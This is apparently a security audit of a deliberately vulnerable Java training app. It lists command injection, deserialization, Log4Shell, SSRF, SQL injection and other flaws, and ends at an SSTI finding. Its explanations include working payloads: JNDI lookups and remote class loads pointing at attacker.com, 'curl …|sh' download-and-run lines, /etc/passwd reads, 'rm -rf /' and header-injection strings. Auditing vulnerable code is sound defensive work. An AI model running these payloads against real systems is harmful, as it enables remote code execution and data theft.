
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI endpoint exposing deserialization attack surface
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application starts an RMI registry on port 1099 (a well-known port frequently targeted by scanners) and exports a remote object with no authentication, transport encryption (no SSL/TLS socket factory is configured), or access restriction. Any network client that can reach port 1099 can connect to the registry and invoke the exported object. RMI communication relies on Java native serialization: both the registry and the RMI server runtime accept and deserialize attacker-controlled data streams, which is the classic attack surface exploited by tools such as `ysoserial` (e.g., `RMIRegistryExploit`, `JRMPListener`/`JRMPClient` gadget chains). Depending on the JDK version and the presence of gadget classes on the classpath, a remote attacker can achieve remote code execution; even without a gadget chain, the remote object is callable by anyone on the network. Mitigations: do not expose RMI on an untrusted network, enable `java.rmi.server.useCodebaseOnly=true` and a `RMIClientSocketFactory`/`RMIServerSocketFactory` with TLS and client authentication, restrict deserialization filters (JEP 290 / JEP 415), and firewall port 1099.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via unvalidated `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a command string that is passed to `sh -c`, so any shell metacharacter is interpreted by the shell. An attacker sends `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or uses backticks, `$(...)`, `&&`, `|`, etc.) and arbitrary commands execute on the server with the privileges of the application. Since the process output is returned in the HTTP response (`convertStreamToString(process.getInputStream())`), this is a fully interactive remote code execution with output feedback, enabling reading of sensitive files, exfiltration, and full server compromise.

### [CRITICAL] OS Command Injection via attacker-controlled `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `Host` HTTP header is fully attacker-controlled and is concatenated into a `sh -c` command string. An attacker sends a request such as:
```
GET /codeinject/host HTTP/1.1
Host: hacked by joychou;cat /etc/passwd
```
The shell interprets the injected `;cat /etc/passwd`, executing arbitrary commands. The command output is returned in the HTTP response, giving the attacker direct feedback. This is unauthenticated remote code execution; the only difference from the first endpoint is that the payload is delivered via a header instead of a query parameter.

Note: the third endpoint (`/codeinject/sec`, line 53) applies `SecurityUtil.cmdFilter` before interpolation, so it is not reported as vulnerable based on this file alone — its safety depends on the (not shown) filter implementation, and any weakness there would reintroduce the same injection.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: arbitrary Origin reflected with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects the attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` and simultaneously sets `Access-Control-Allow-Credentials: true`. Any origin is therefore allowed to make credentialed cross-origin requests and read the response. An attacker hosting a malicious page can trigger the victim's browser to send a request (with cookies/session attached) to `/cors/vuln/origin` and read the returned data, enabling theft of authenticated user data (here the user info JSON, and any other credentialed endpoint configured the same way).

### [LOW] Permissive wildcard CORS on data-returning endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *`, allowing any website to read the response cross-origin via JavaScript. Because credentials cannot be used with the wildcard, cookie-based data theft is not possible, but any non-cookie-authenticated context (e.g., tokens in URL, internal-network access without auth) still allows arbitrary sites to read the response content. Impact is limited here since the returned data is static, but the pattern is unsafe if reused for sensitive endpoints.

_No other vulnerabilities found._ (The `/sec/*` endpoints rely on whitelist/`checkOrigin` logic in classes not shown, so no concrete weakness can be confirmed for them from this file alone.)

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java native deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The endpoint deserializes a fully attacker-controlled Base64 blob taken from the `rememberMe` cookie with a plain `ObjectInputStream` and no class filtering. Any unauthenticated attacker can supply a serialized gadget-chain payload (e.g., ysoserial `CommonsCollections5`, as documented in the code comment itself) and achieve remote code execution on the server. No authentication is required, so this is a direct unauthenticated RCE.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` on untrusted input leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` allows the JSON input to specify arbitrary concrete types (`["com.x.Y", {...}]`), so an attacker controlling the `payload` request parameter can instantiate arbitrary classes with attacker-controlled properties. Combined with any gadget class on the classpath (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` performing a JNDI lookup, as noted in the comment on line 87), this enables remote code execution via JNDI injection or other deserialization gadgets. The safe alternative is a restricted `activateDefaultTyping(..., JsonTypeInfo.As.PROPERTY, ...)` with a validated `PolymorphicTypeValidator`, or disabling polymorphic typing entirely.

### [MEDIUM] Deserialization protection relies solely on a bypassable class blacklist
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-694
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint still deserializes attacker-controlled cookie data, attempting to mitigate RCE only by rejecting classes on a static blacklist (`AntObjectInputStream`). Blacklist-based deserialization filters are inherently bypassable: any gadget class not present on the list (new gadgets, gadgets from other libraries on the classpath, or JDK classes not enumerated) can still be used for code execution. The correct fix is an allowlist of expected classes (e.g., `ObjectInputFilter` with a whitelist) or, better, not deserializing untrusted input at all. As written, this endpoint remains an exploitable deserialization sink.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of user-controlled input leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    ...
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
```
- **Explanation**: The `/fastjson/deserialize` endpoint passes the raw, attacker-controlled POST body directly to `JSON.parseObject(params)` without any `@type`/autoType restrictions shown. Fastjson's `parseObject` supports the `@type` key to instantiate arbitrary classes and invoke their setters/getters. On vulnerable fastjson versions (e.g., ≤ 1.2.24, or later versions where autoType is re-enabled or bypassed via known gadget bypasses such as 1.2.47/1.2.68), an attacker submits a payload like `{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl", "_bytecodes":["...malicious bytecode..."], ...}` (or the `JdbcRowSetImpl` JNDI gadget) to achieve unauthenticated Remote Code Execution on the server. The `main` method in the same file (lines 30–34) even contains a working TemplatesImpl RCE gadget payload (`JSON.parseObject(payload, Feature.SupportNonPublicField)`), confirming the application's dependency is used in a gadget-exploitable manner. Impact is full server compromise: arbitrary command execution, data theft, and lateral movement. Remediation: upgrade fastjson to a patched version with safeMode/autoType disabled, or replace with a library that does not perform polymorphic type instantiation on untrusted input.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Unrestricted file upload with path traversal allowing arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type) / CWE-22 (Path Traversal)
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `/file/upload` endpoint performs **no validation whatsoever** on the uploaded file (no extension whitelist, no MIME check, no content check) and concatenates the client-controlled `file.getOriginalFilename()` directly into the destination path. An attacker can:
  1. Upload any file type (e.g., a JSP webshell if the host serves an executable context, cron files, SSH keys, startup scripts).
  2. Use traversal sequences in the multipart filename (e.g., `../../../../etc/cron.d/pwn` or `../../webapps/ROOT/shell.jsp`) to write the file **outside** `/tmp/` at an attacker-chosen location, since `Paths.get("/tmp/" + "../../etc/cron.d/pwn")` resolves outside the intended directory.

  Impact is full server compromise: arbitrary file creation/overwrite with attacker-controlled content anywhere the application user has write permission.

### [HIGH] Path traversal in "picture only" upload bypasses intended directory
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92,144`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even though this endpoint validates the extension, MIME type, and image content, the destination path is built from the raw original filename. A filename such as `../../../home/user/.config/evil.jpg` passes the `.jpg` whitelist check (the suffix is taken from the last `.`), passes the image-content check (the content is a genuine image), and is then written to an arbitrary location via `Files.write`. An attacker can overwrite image-named files anywhere writable by the app user (e.g., overwrite files consumed by other processes, deface assets, or plant content in predictable locations).

### [HIGH] Arbitrary file deletion via attacker-controlled path passed to deleteFile
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107,125,136` (with `deleteFile` at 157-166)
- **CWE**: CWE-22 (Path Traversal) / CWE-73 (External Control of File Name or Path)
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
...
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: On every validation-failure branch, `deleteFile(filePath)` is called with a path derived from the client-supplied original filename. Because the path is not canonicalized, a request with filename `../../../tmp/important.db` (with any extension, valid or invalid) causes the application to attempt deletion of that arbitrary file with the privileges of the application user. An attacker can delete configuration files, databases, or other application state, causing denial of service or undermining integrity of other components.

### [MEDIUM] Race condition on shared static temp-file path enables wrong-file deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36,132,178`
- **CWE**: CWE-362 (Race Condition) / CWE-367 (TOCTOU)
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
boolean isImageFlag = isImage(excelFile);
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a shared static field written in `convert()` and read later in `uploadPicture()`. With concurrent requests, request A can overwrite `randomFilePath` set by request B before B calls `deleteFile(randomFilePath)`, causing B to delete A's temp file (or vice versa). Combined with the fact that `deleteFile` deletes whatever file the string points to, concurrent attackers can interfere with each other's validation flow; more importantly, the non-thread-safe global state makes the delete logic operate on a path that was never validated by the current request. This is a concrete concurrency flaw in a security-sensitive code path, though exploitability requires concurrent access.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT session cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries the JWT that authenticates the user (it is later trusted by `/jwt/getName` to identify the user). The cookie is created without `cookie.setHttpOnly(true)`, so it is readable by client-side JavaScript. If any XSS exists anywhere on the site (the cookie path is `/`, so it is exposed to every page), an attacker can exfiltrate the JWT via `document.cookie` and replay it to impersonate the victim for up to 1 day, bypassing any server-side session protections. Adding `HttpOnly` (and ideally `SameSite`) would mitigate this.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — Remote Code Execution via unsanitized user input passed to Log4j (JNDI lookup injection)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to the Log4j 2 logger. If a vulnerable version of Log4j (< 2.15.0, e.g., 2.14.1) is on the classpath, the message formatter performs JNDI lookups on `${jndi:...}` expressions. An attacker sends `GET /log4j?token=${jndi:ldap://attacker.com/Exploit}` and the application connects to the attacker-controlled LDAP/RMI server, loads and instantiates a remote class, achieving unauthenticated remote code execution on the server. Even though the comment notes default log levels (error/fatal/off) still trigger it because `logger.error` is used, the only real fix is upgrading Log4j to ≥ 2.17.x / applying mitigation (`log4j2.formatMsgNoLookups=true`) or removing user input from log statements. The same flaw is present at line 26 in `main`, but the HTTP endpoint at line 20 is the remotely exploitable path.

### [LOW] Reflected XSS via raw String return in @RestController
- **File**: `src/main/java/org/joychou/controller/Log4j.java:21`
- **CWE**: CWE-79
- **Evidence**:
```java
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The unvalidated, unencoded user-supplied `token` is reflected directly in the HTTP response. When the client sends `Accept: text/html`, Spring's `StringHttpMessageConverter` serves the raw string as HTML, so a payload like `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>` in the `token` parameter executes in the victim's browser. An attacker can craft a link to `/log4j?token=<script>...` to hijack sessions or perform actions in the victim's context. Impact is limited to the reflected context, hence LOW.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated arbitrary file read via path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27` (and `:43-45`)
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory, 'Path Traversal')
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed directly, without any validation or canonicalization, into `new File(imgFile)` / `Paths.get(imgFile)` and its contents are read and returned to the client (Base64-encoded). An unauthenticated attacker can supply absolute paths (e.g. `filepath=/etc/passwd`) or traversal sequences (e.g. `filepath=../../../../../etc/passwd`, as documented in the endpoint's own comment) to read arbitrary files readable by the application process. This leaks sensitive data such as configuration files, hardcoded credentials in `application.properties`, private keys, or source code, and on Windows or with container deployments can expose secrets enabling further compromise. The `/path_traversal/sec` endpoint attempts to mitigate this with `SecurityUtil.pathFilter`, but the vulnerable endpoint remains fully exposed.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-95 (Eval Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` without any sandboxing, method blacklist, or `QLExpressRunStrategy` hardening. QLExpress evaluates the expression with full access to the JVM, allowing an attacker to instantiate arbitrary classes and invoke arbitrary methods. As the code comment itself demonstrates, an attacker can send a body such as:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```
to load and execute a malicious class from a remote server, achieving unauthenticated pre-auth remote code execution on the host. The result of the execution is even echoed back in the HTTP response (`r.toString()`), which also enables arbitrary file reads (e.g., `new java.io.File('/etc/passwd')` content disclosure) and helps exfiltrate command output.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or sanitization. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any command, e.g. `cmd=sh -c "curl attacker.com/shell|sh"` since the string is tokenized/shell-executed depending on form) and executes arbitrary operating-system commands on the server, returning the output in the HTTP response. This is unauthenticated remote code execution with full server privileges.

### [CRITICAL] OS Command Injection via `ProcessBuilder` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `cmd` request parameter is passed as the command body to `/bin/sh -c`, so shell metacharacters are fully interpreted. An attacker sends `GET /rce/ProcessBuilder?cmd=cat+/etc/passwd` or any arbitrary shell pipeline (`?cmd=curl%20http://evil/x|sh`) and achieves unauthenticated remote code execution; the command output is even echoed back in the HTTP response.

### [CRITICAL] Remote Code Execution via Nashorn script engine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-95 (also CWE-918)
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is embedded into a `load("...")` JavaScript expression evaluated by the Nashorn engine. Nashorn's `load()` fetches the URL and executes its content with full Java bridge access (`java.lang.Runtime`, etc.), as the in-code POC comment demonstrates (`java.lang.Runtime.getRuntime().exec(...)`). An attacker hosts a malicious `.js` file and sends `GET /rce/jscmd?jsurl=http://attacker.com/pwn.js` to achieve unauthenticated RCE. Additionally, since the server fetches an arbitrary URL, this is also an SSRF vector (CWE-918) usable to reach internal services.

### [CRITICAL] Unsafe SnakeYAML deserialization leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary Java object instantiation via YAML tags. The documented payload (`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://.../yaml-payload.jar"]]]]`) instantiates a `URLClassLoader` pointing at an attacker-controlled JAR and a `ScriptEngineManager`, whose factory loading executes attacker code from the remote JAR — unauthenticated RCE via `GET /rce/vuln/yarm?content=<payload>`. (Note: the `/rce/sec/yarm` endpoint using `SafeConstructor` is the correct mitigation and is not reported.)

### [CRITICAL] Arbitrary Groovy code execution from user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-95
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code, which by default has full access to Java APIs. An attacker sends `GET /rce/groovy?content="curl http://attacker/shell".execute()` (or any Groovy/Java expression, e.g. `"rm -rf /".execute()`), achieving unauthenticated remote code execution on the server.

### [HIGH] Unauthenticated exposure of multiple RCE endpoints (missing access control)
- **File**: `src/main/java/org/joychou/controller/Rce.java:26-27`
- **CWE**: CWE-306 / CWE-862
- **Evidence**:
```java
@RestController
@RequestMapping("/rce")
public class Rce {
```
- **Explanation**: The controller exposes code/command-execution functionality (`/rce/runtime/exec`, `/rce/ProcessBuilder`, `/rce/jscmd`, `/rce/vuln/yarm`, `/rce/groovy`) as plain `@GetMapping` endpoints with no authentication, authorization, or role checks anywhere in the class. Any unauthenticated network client able to reach the application can invoke these endpoints directly, which is what makes the injection flaws above trivially exploitable remotely. Even if the code-execution sinks were fixed, this class provides no access control over inherently dangerous functionality.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a plain `Statement`. An attacker can send e.g. `?username=' OR '1'='1` to dump all users, or use `UNION SELECT` / stacked-queries techniques to extract or tamper with arbitrary database data (including password hashes returned in the response body, see line 71-72).

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
...
ResultSet rs = st.executeQuery();
```
- **Explanation**: Using `PreparedStatement` does not provide any protection when user input is concatenated into the SQL string before it is prepared. The `username` parameter is attacker-controlled, so injection payloads such as `joychou' or 'a'='a` (as noted in the code's own comment) bypass the query logic and allow full data exfiltration or manipulation.

### [HIGH] SQL Injection in MyBatis mapper via `${}` interpolation (vuln01/vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182-184` and `192-194`
- **CWE**: CWE-89
- **Evidence**:
```java
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
...
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The controller passes raw request parameters into MyBatis mappers documented (in the code comments) as building queries like `where username = '${username}'` and `like '%${username}' or '1'='1%'`. MyBatis `${}` performs raw string substitution, so `?username=joychou' or '1'='1` returns every user row, and UNION-based payloads can extract arbitrary tables. The full result set, including the `password` column, is serialized to the attacker in the HTTP response.

### [HIGH] SQL Injection in ORDER BY clause via `${sort}` (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause (per the code comment: `select * from users order by ${sort}`), where bind parameters cannot be used. An attacker controls the entire clause and can inject subqueries such as `?sort=(case when (select substring(password,1,1) from users limit 1)='a' then id else username end)` to blind-extract data, or `?sort=id desc--` (shown in the comment) to alter query semantics.

### [MEDIUM] Password values returned in HTTP responses and written to logs
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70-74` (also lines 114-118, 156-160)
- **CWE**: CWE-359 (Exposure of Private Personal Information) / CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: The endpoints select `* from users` and return each row's `password` column both in the HTTP response body and in application logs. Combined with the SQL injection flaws above (or even the "secure" `/sqli/jdbc/sec` and `/sqli/mybatis/sec01` endpoints, which return full `User` objects), any user record's credential material is exposed to the caller and to anyone with access to log storage.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery with arbitrary protocol support (file:// read)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is fully attacker-controlled and passed to `URLConnection` with no scheme or host validation. As documented in the comment, protocols such as `file`, `ftp`, `jar`, and `netdoc` are supported. An attacker requests `?url=file:///etc/passwd` (or `file:///C:/windows/win.ini`) and the file contents are returned in the HTTP response, allowing arbitrary local file read. The endpoint is also reachable unauthenticated via GET.

### [CRITICAL] Server-Side Request Forgery in file download endpoint (arbitrary file read / internal SSRF)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: `openStream()` is called on a raw attacker-supplied URL with no validation and no SSRF hook (unlike the `/sec` endpoints). `file:///etc/passwd` streams local files back to the attacker; `http://169.254.169.254/latest/meta-data/` or internal services (`http://127.0.0.1:6379/`) can be probed/exploited from the server's network position. There is no authentication on the endpoint.

### [HIGH] Server-Side Request Forgery via HttpURLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Attacker-controlled `url` is fetched with no scheme/host validation and redirects are followed by default. An attacker can reach internal services, cloud metadata endpoints (169.254.169.254), or pivot into the internal network, with the response body returned to them.

### [HIGH] Server-Side Request Forgery via HttpAsyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Same unvalidated user-supplied URL passed to an HTTP client that follows redirects, enabling requests to internal hosts/metadata services with response content reflected back to the attacker.

### [HIGH] Server-Side Request Forgery via Hutool HttpUtil
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` fetches an attacker-controlled URL with no validation, allowing internal network access, cloud metadata theft, and interaction with internal unauthenticated services (e.g., Redis via gopher-style abuse is limited here, but port scanning and internal API calls are fully possible).

### [HIGH] Server-Side Request Forgery via RestTemplate with redirects followed
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The attacker-controlled URL is fetched by `RestTemplate` without any SSRF check; `RequestHttp` follows redirects, so even if any allowlisting existed at the first hop it could be bypassed via a redirect to an internal target.

### [HIGH] DNS rebinding bypass of SSRF check (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (also CWE-367 TOCTOU)
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is resolved and validated by `checkSSRFWithoutRedirect`, then fetched separately by `HttpUtil.get`, which performs a second DNS resolution. Setting the negative TTL to 0 (and the endpoint's design) makes a DNS-rebinding attack trivial: the attacker's domain first resolves to a public IP to pass the check, then re-resolves to `127.0.0.1`/internal IPs for the actual fetch, defeating the check. Additionally, `Security.setProperty` mutates JVM-global DNS caching behavior, weakening DNS-based protections for the entire application, not just this request.

### [MEDIUM] HTTP response header injection via unsanitized filename in Content-Disposition
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```java
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived directly from the attacker-controlled `url` parameter and placed into the `Content-Disposition` header without filtering CR/LF. A request such as `?url=http://x/a%0d%0aSet-Cookie:%20session=attacker%0d%0aLocation:%20http://evil.com` injects arbitrary response headers (response splitting/queue poisoning, session-fixation via injected `Set-Cookie`, cached-response poisoning).

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
